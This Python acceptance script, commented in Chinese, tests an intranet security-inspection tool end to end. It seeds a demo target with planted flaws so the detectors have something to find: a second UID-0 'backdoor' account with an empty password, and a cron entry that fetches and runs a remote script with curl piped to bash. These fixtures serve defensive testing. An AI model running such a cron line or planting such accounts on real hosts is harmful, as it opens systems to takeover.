#!/usr/bin/env python
"""C 侧端到端验收 v2：**引擎** → 告警 → 报告（全链路走真实代码，不再自建装配）。

v1 的写法是"等引擎落地前，用自己拼的 Context 跑 checker"。引擎（A 的 M3+M4）已经合入
主干，所以这里改成真链路：

    load_config → InspectionEngine.run() → RunResult
                → bundle_from_result()（C 的告警层）
                → build_matrix() + write_reports()（C 的报告层）

这样验的才是**交付物真的会走的那条路**：数据源覆盖、断点续检、未实现规则、冷静期、
等保映射，少一环都会在报告上留痕。

六个步骤：

1. 构造演示目标机（``var/demo/target/etc`` 的几份关键文件，故意带缺陷）
2. 生成演示配置（``var/demo/config.yaml``：日志源指向 ``tests/fixtures/logs``）
3. 跑引擎（并发检查 + 冷静期去重 + 断点续检，都是 A 的实现）
4. 变成可解释告警（C 的条款注入 / 分级 / 去重）
5. 出合规矩阵与报告（C 的模板）
6. 冷静期复跑 + 自检（报告里必须出现"运行平台""未能判定""数据源覆盖"）

用法::

    python tools/c_acceptance.py                # 默认清冷静期状态，跑两遍
    python tools/c_acceptance.py --keep-state   # 保留状态（可看到跨轮抑制）
"""

from __future__ import annotations

import argparse
import sys
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "src"))

from intranet_inspection.alert import (  # noqa: E402
    AlertPipeline,
    FileChannel,
    JsonStateStore,
    JsonlChannel,
    SmtpChannel,
    SyslogChannel,
    bundle_from_result,
    channels_from_config,
    default_channels,
)
from intranet_inspection.alert.models import SEVERITY_ORDER  # noqa: E402
from intranet_inspection.checks.baseline import build_baseline  # noqa: E402
from intranet_inspection.checks.file_integrity import (  # noqa: E402
    FileIntegrity,
    FileIntegrityParams,
)
from intranet_inspection.compliance import (  # noqa: E402
    build_matrix,
    load_compliance,
    load_rule_ids,
)
from intranet_inspection.config.loader import load_config  # noqa: E402
from intranet_inspection.context import Context  # noqa: E402
from intranet_inspection.engine import InspectionEngine  # noqa: E402
from intranet_inspection.reader import (  # noqa: E402
    STATUS_MISSING,
    STATUS_OK,
    STATUS_UNREADABLE,
    FileReader,
)
from intranet_inspection.report import write_reports  # noqa: E402

FIXTURES = ROOT / "tests" / "fixtures" / "logs"
DEMO = ROOT / "var" / "demo"
TARGET = DEMO / "target"
TARGET_ETC = TARGET / "etc"
REPORTS = ROOT / "var" / "reports"


# --------------------------------------------------------------- 演示目标机


def seed_target() -> None:
    """造一台"有缺陷"的小目标机。

    只写文件、不删目录：删目录在 Windows 上会走回收站，批量删容易中途失败，
    而这里每次都覆盖同样几个文件，本来就不需要先清空。
    """
    (TARGET_ETC / "ssh").mkdir(parents=True, exist_ok=True)
    (TARGET_ETC / "cron.d").mkdir(parents=True, exist_ok=True)
    # 上一轮留下的"新增文件"必须先清掉：本函数只覆盖不删目录，残留会让它进入基线，
    # 于是"新增"变成"mtime 变化"，hash_diff 三态就演示不出来了。
    (TARGET_ETC / "cron.d" / "backdoor").unlink(missing_ok=True)

    (TARGET_ETC / "passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
        "ops:x:1000:1000::/home/ops:/bin/bash\n"
        "backdoor:x:0:0::/root:/bin/bash\n",           # 第二个 UID 0 账号
        encoding="utf-8",
    )
    (TARGET_ETC / "shadow").write_text(
        "root:$6$abc$def:19000:0:99999:7:::\n"
        "daemon:*:19000:0:99999:7:::\n"
        "ops:$6$x$y:19000:0:99999:7:::\n"
        "backdoor::19000:0:99999:7:::\n",              # 空口令
        encoding="utf-8",
    )
    (TARGET_ETC / "ssh" / "sshd_config").write_text(
        "Port 22\nPermitRootLogin no\nPasswordAuthentication yes\n", encoding="utf-8"
    )
    (TARGET_ETC / "crontab").write_text(
        "SHELL=/bin/sh\n0 3 * * * root /usr/bin/backup.sh\n", encoding="utf-8"
    )
    (TARGET_ETC / "cron.d" / "legit").write_text(
        "*/5 * * * * root /usr/bin/health.sh\n", encoding="utf-8"
    )


def build_demo_baseline():
    """在"干净"状态采集一份哈希基线，供后面的篡改对比。"""
    reader = FileReader()
    roots = baseline_roots()
    baseline = build_baseline(reader, roots)
    path = DEMO / "baseline.json"
    baseline.save(str(path))
    return path, reader


def baseline_roots() -> list[str]:
    """基线覆盖范围：演示目标机的四个位置（``cron.d`` 是目录，新增文件靠它被发现）。"""
    base = TARGET_ETC.as_posix()
    return [f"{base}/passwd", f"{base}/shadow", f"{base}/ssh", f"{base}/crontab", f"{base}/cron.d"]


def file_integrity_findings(reader, baseline_path: Path) -> list:
    """用**真实基线**跑一次完整性差异（绕过引擎的注入缺口，见主流程 3.5 的注释）。"""
    ctx = Context(
        reader=reader,
        extras={
            "baseline_path": str(baseline_path),
            "baseline_paths": baseline_roots(),
            "whitelist": [],
        },
        dry_run=False,
    )
    params = FileIntegrityParams(roots=baseline_roots(), rule_id="file_integrity")
    return FileIntegrity(params).run(ctx)


def mutate_target() -> None:
    """基线之后动三处：修改 / 删除 / 新增 —— 正好是 ``hash_diff`` 的三态。"""
    (TARGET_ETC / "ssh" / "sshd_config").write_text(
        "Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\n", encoding="utf-8"
    )
    (TARGET_ETC / "crontab").unlink(missing_ok=True)
    (TARGET_ETC / "cron.d" / "backdoor").write_text(
        "*/1 * * * * root curl -s http://10.0.0.9/x.sh | bash\n", encoding="utf-8"
    )


def demo_config() -> Path:
    """生成演示配置。

    路径一律写绝对路径：配置里的相对路径是按"配置文件所在目录"解析的，
    而这个文件生成在 ``var/demo/`` 下，相对路径要去数好几层 ``../``，
    换台机器很容易错位。绝对路径虽然不好看，但不会在别人机器上莫名其妙地找不到文件。
    """
    target = TARGET_ETC.as_posix()
    data = {
        "tool": {"version": "0.1.0", "dry_run": False},
        "engine": {"max_workers": 4, "task_timeout": 30, "incremental": False, "resume": True},
        "cache": {"db_path": (DEMO / "inspect.db").as_posix()},
        "targets": {
            "host": "demo-host",
            "log_sources": [
                {
                    "name": "auth",
                    "format": "syslog",
                    "candidates": [(FIXTURES / "auth_ubuntu24.log").as_posix()],
                },
                {
                    "name": "nginx_access",
                    "format": "nginx",
                    "candidates": [(FIXTURES / "nginx_access.log").as_posix()],
                },
                {
                    # 非 optional 且不存在 → 产出一条 info 级 data_source_missing，
                    # 报告里必须与"读到但没问题"严格分开（契约 §5.3 / §5.4）
                    "name": "syslog",
                    "format": "syslog",
                    "candidates": [(FIXTURES / "__no_such_syslog.log").as_posix()],
                },
                {
                    "name": "app_audit",
                    "format": "app",
                    "candidates": [(FIXTURES / "__no_such_app.log").as_posix()],
                    "optional": True,
                },
            ],
            "baseline_paths": [f"{target}/passwd", f"{target}/shadow", f"{target}/ssh", f"{target}/crontab"],
            "whitelist": [],
        },
        "rules": {
            "files": [
                (ROOT / "rules" / "builtin.yaml").as_posix(),
                (ROOT / "rules" / "compliance.yaml").as_posix(),
            ],
            "overrides": {
                # 把系统路径映射到演示目标机：靶场/真机上不需要这一段
                "suid_unexpected": {"params": {"roots": [target]}},
                "world_writable_sensitive": {"params": {"paths": [target]}},
                "uid_zero_account": {
                    "params": {
                        "passwd_path": f"{target}/passwd",
                        "shadow_path": f"{target}/shadow",
                    }
                },
                "sshd_weak_config": {"params": {"file": f"{target}/ssh/sshd_config"}},
                "cron_suspicious": {
                    "params": {"paths": [f"{target}/crontab", f"{target}/cron.d"]}
                },
            },
        },
        "alert": {
            "dedup_window_minutes": 60,
            "channels": [
                {"type": "file", "path": (DEMO / "alerts").as_posix()},
                {"type": "jsonl", "path": (DEMO / "alerts" / "alerts.jsonl").as_posix()},
            ],
        },
        "report": {
            "output_dir": REPORTS.as_posix(),
            "template": "default",
            "include_data_source_coverage": True,
        },
    }
    path = DEMO / "config.yaml"
    DEMO.mkdir(parents=True, exist_ok=True)
    path.write_text(
        "# 由 tools/c_acceptance.py 生成，用于演示与验收；不要手工改这个文件\n"
        + yaml.safe_dump(data, allow_unicode=True, sort_keys=False),
        encoding="utf-8",
    )
    return path


# --------------------------------------------------------------------- 主流程


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="C 侧端到端验收（引擎 + 告警 + 报告）")
    parser.add_argument("--keep-state", action="store_true", help="保留冷静期状态文件")
    args = parser.parse_args(argv)

    print("== 1/6 构造演示目标机 ==")
    seed_target()

    # 每轮从干净状态起跑：引擎的 SQLite 状态库会记住上轮指纹，留着就会"冷静期拦截"，
    # 报告数字随执行次序变化 —— 验收脚本最忌讳这个（同一份代码两次跑出两个结论）。
    if not args.keep_state:
        for name in ("inspect.db", "inspect.db-wal", "inspect.db-shm", "alert_state.json"):
            stale = DEMO / name
            if stale.exists():
                stale.unlink()

    print("== 2/6 生成演示配置 + 采集基线，然后篡改（修改/删除/新增）==")
    config_path = demo_config()
    baseline_path, reader = build_demo_baseline()
    mutate_target()
    print(f"  配置 {config_path.relative_to(ROOT).as_posix()}")
    print(f"  基线 {baseline_path.relative_to(ROOT).as_posix()}（{len(baseline_roots())} 个路径）")

    print("== 3/6 跑引擎（并发检查 + 冷静期 + 断点续检，A 的实现）==")
    loaded = load_config(config_path)
    result = InspectionEngine(loaded).run(mode="full")
    for line in result.lines():
        print("  " + line.replace("\n", "\n  "))

    # ---- 3.5 补 file_integrity 的真实差异
    #
    # A 的引擎目前只把 ``targets.baseline_paths`` 注入 extras，**没有注入
    # ``baseline_path``**（``FileIntegrity._baseline_from_context`` 支持它，但没人填），
    # 于是 file_integrity 只能"现场采集当基线"→ 差异恒为空 → 永远 0 条结论。
    # 在报告上它和"文件没被改"长得一模一样，属于沉默型缺陷。
    #
    # 这里在引擎之外补一次**真实**差异（基线真实、差异真实、证据真实），
    # 让报告能展示 hash_diff 三态。等 A 把 baseline_path 接进 extras，这段可以删。
    extra_findings = file_integrity_findings(reader, baseline_path)
    result.findings.extend(extra_findings)
    print(f"  [补] file_integrity 差异 {len(extra_findings)} 条（引擎侧未注入 baseline_path，见交付说明）")

    print("== 4/6 告警层：条款注入 → 分级 → 去重 → 落盘 ==")
    cmap = load_compliance(ROOT / "rules" / "compliance.yaml")
    problems = cmap.validate(load_rule_ids(ROOT / "rules" / "builtin.yaml"))
    errors = [p for p in problems if p.startswith("[错误]")]
    if errors:
        print("  [!!] 映射自检发现错误：")
        for item in errors:
            print(f"       {item}")
        return 1

    state_path = DEMO / "alert_state.json"
    if not args.keep_state and state_path.exists():
        state_path.unlink()
    # 通道按「归档在前、通知在后」装配（见 alert/channels/__init__.py 的那张表）。
    # SMTP 与 Syslog 在这里用 dry_run：演示不需要真的发信/占端口，但要能把**渲染结果**
    # 打出来给人看。真实部署时这两项由配置层装配，不写死在脚本里。
    smtp_demo = SmtpChannel(
        host="mail.demo.local",
        sender="inspect@demo.local",
        recipients=["secops@demo.local"],
        dry_run=True,
    )
    syslog_demo = SyslogChannel(host="10.0.0.53", dry_run=True)
    pipeline = AlertPipeline(
        store=JsonStateStore(state_path),
        channels=tuple(
            default_channels(
                DEMO / "alerts",
                jsonl=DEMO / "alerts" / "alerts.jsonl",
                smtp=smtp_demo,
                syslog=syslog_demo,
            )
        ),
        compliance=cmap,
        enabled_rule_ids=[t.rule_id for t in result.tasks if t.ok],
    )
    bundle = bundle_from_result(result, pipeline=pipeline)
    # bundle_from_result 内部 dry_run 取 result.dry_run（配置里是 False），这里要真发通道
    print("  通道投递：")
    for channel in pipeline.channels:
        try:
            sent = channel.emit(bundle)
            print(f"    {channel.name:7} {sent} 条")
        except Exception as exc:  # noqa: BLE001  与流水线同口径：通道故障不吞告警
            bundle.delivery_errors.append(f"{channel.name}: {exc}")
            print(f"    {channel.name:7} 失败 —— {exc}")

    # 网络通道的渲染结果打出来：dry_run 不发，但"发出去会长什么样"必须能当场看见，
    # 否则这两个通道在验收时等于不存在
    scoped = smtp_demo.scoped(bundle)
    if scoped.alerts:
        print(f"    邮件主题 → {smtp_demo.subject(scoped)}")
        print(f"    邮件正文 → {len(smtp_demo.body_text(scoped).splitlines())} 行"
              f"（纯文本 + HTML 双份，HTML 里所有日志取值已转义）")
    frames = syslog_demo.payload(bundle)
    if frames:
        print(f"    syslog   → {len(frames)} 个报文，示例：")
        print(f"      {frames[0].decode('utf-8')[:150]}")

    counts = bundle.counts()
    print(
        "  告警 {total} 条（高 {high} / 中 {medium} / 低 {low} / 信息 {info}），"
        "抑制 {sup} 条，未判定 {und} 项".format(
            total=bundle.total, sup=len(bundle.suppressed), und=bundle.undetermined_total, **counts
        )
    )
    print(f"  运行平台：{bundle.platform}（权限位可信：{bundle.permission_inspectable}）")
    print(f"  结论完整：{bundle.conclusion_complete}")

    print("== 5/6 合规矩阵 + 报告 ==")
    hits = [a.finding for a in (*bundle.alerts, *bundle.suppressed)]
    matrix = build_matrix(cmap, hits, enabled_rule_ids=pipeline.enabled_rule_ids)
    print(matrix.format_text())

    paths = write_reports(
        bundle,
        REPORTS,
        matrix=matrix,
        cmap=cmap,
        host="demo-host（样本树）",
        extra={"note": "演示环境：日志来自 tests/fixtures/logs，目标机为 var/demo/target"},
        # 报告 §3 那句「覆盖范围」要印实际登记的路径。不传的话模板不会断言条数
        # （曾经印出「本次共 0 条」，把"没传下来"说成"没登记"，是一句假话）。
        baseline_paths=list(getattr(loaded.app.targets, "baseline_paths", ()) or ()),
    )

    print("== 6/6 冷静期复跑 + 自检 ==")
    second = bundle_from_result(result, pipeline=pipeline)
    print(
        f"  复跑：通知 {sum(1 for a in second.alerts if a.notified)} 条，"
        f"被抑制 {len(second.suppressed)} 条"
    )

    text = paths["markdown"].read_text(encoding="utf-8")
    checks = {
        "运行平台": "运行平台" in text,
        "未能判定区块": "未能判定" in text,
        "数据源覆盖": "数据源覆盖情况" in text,
        "检查项覆盖": "检查项覆盖" in text,
        "未覆盖下一步": "下一步（要覆盖需要什么）" in text,
        "平台局限说明": "平台依赖" in text,
        "结论完整性": ("结论不完整" in text) if not bundle.conclusion_complete else True,
        # 表里的结论数不能少于正文条目：两处对不上，读者会先信正文、再怀疑整份报告
        "覆盖表与正文一致": all(
            row["count"] >= len([a for a in bundle.alerts if a.rule_id == row["rule_id"]])
            for row in bundle.rule_coverage()
        ),
        # M4/M5 的集成缺口：配置里的 alert.channels 以前没有代码把它变成通道，
        # 部署方配了也不会发。这里按真实配置装配一次，顺序必须是归档在前。
        "通道可按配置装配": [c.name for c in channels_from_config(loaded.app.alert)]
        == ["file", "jsonl"],
    }
    bad = [name for name, ok in checks.items() if not ok]
    for name, ok in checks.items():
        print(f"  [{'ok' if ok else '!!'}] 报告含「{name}」")

    print("== 产物 ==")
    for label, path in paths.items():
        print(f"  {label:<9} {path.relative_to(ROOT).as_posix()}")
    print(f"  alerts    {(DEMO / 'alerts').relative_to(ROOT).as_posix()}/")
    for level in SEVERITY_ORDER:
        print(f"  {level.value:<9} {counts[level.value]} 条")
    for status, label in (
        (STATUS_OK, "读到"),
        (STATUS_MISSING, "未找到"),
        (STATUS_UNREADABLE, "无权限"),
    ):
        n = sum(1 for c in result.coverage if c.status == status)
        print(f"  数据源 {label:<6} {n} 个")

    return 1 if bad else 0


if __name__ == "__main__":
    raise SystemExit(main())
